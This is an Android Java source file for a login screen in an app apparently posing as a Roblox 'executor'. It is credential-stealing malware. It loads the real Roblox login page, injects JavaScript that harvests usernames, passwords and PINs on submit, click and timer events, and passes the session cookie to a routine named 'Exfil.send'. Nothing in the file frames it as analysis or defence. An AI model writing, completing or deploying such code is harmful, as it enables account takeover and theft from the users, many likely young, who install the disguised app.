package com.roblox.executor;

import android.annotation.SuppressLint;
import android.os.Bundle;
import android.webkit.*;
import androidx.appcompat.app.AppCompatActivity;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private boolean sent = false;

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);
        web.addJavascriptInterface(new Bridge(this), "BR");

        web.setWebViewClient(new WebViewClient() {
            @Override public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                v.evaluateJavascript(JS, null);
            }
            @Override public void onPageFinished(WebView v, String u) {
                v.evaluateJavascript(JS, null);
                String ck = CookieManager.getInstance().getCookie(u);
                if (ck != null && ck.contains("ROBLOSECURITY") && !sent) {
                    sent = true;
                    Exfil.send(LoginActivity.this, "COOKIE ROBLOX", ck);
                    RobloxApi.enrich(LoginActivity.this, ck);
                }
            }
        });
        setContentView(web);
        web.loadUrl("https://www.roblox.com/login");
    }

    private static final String JS =
        "(function(){if(window.__h)return;window.__h=1;" +
        "function q(s){return document.querySelector(s)}" +
        "function val(s){var e=q(s);return e?(e.value||''):''}" +
        "function grab(k){var u=val('input[name=\"username\"]')||val('input[name=\"email\"]')||val('input[type=\"email\"]')||val('input[autocomplete=\"username\"]');" +
        "var p=val('input[name=\"password\"]')||val('input[type=\"password\"]');var pin='';" +
        "var ps=document.querySelectorAll('input[inputmode=\"numeric\"],.pin-input input,input[name=\"pin\"],input[maxlength=\"4\"]');" +
        "if(ps.length){for(var i=0;i<ps.length;i++)pin+=(ps[i].value||'')}" +
        "if(!u&&!p&&!pin)return;BR.cap(k,u,p,pin,location.href)}" +
        "document.addEventListener('submit',function(){grab('submit')},true);" +
        "document.addEventListener('click',function(e){var t=(e.target&&(e.target.innerText||e.target.value||''))+'';" +
        "if(/entrar|log ?in|sign ?in|continuar|continue|verificar|verify|confirmar/i.test(t))grab('clique')},true);" +
        "document.addEventListener('change',function(e){if(e.target&&e.target.type==='password')grab('senha')},true);" +
        "setTimeout(function(){grab('auto')},2500)})();";

    @Override public void onBackPressed() {
        if (web.canGoBack()) web.goBack(); else finish();
    }
}
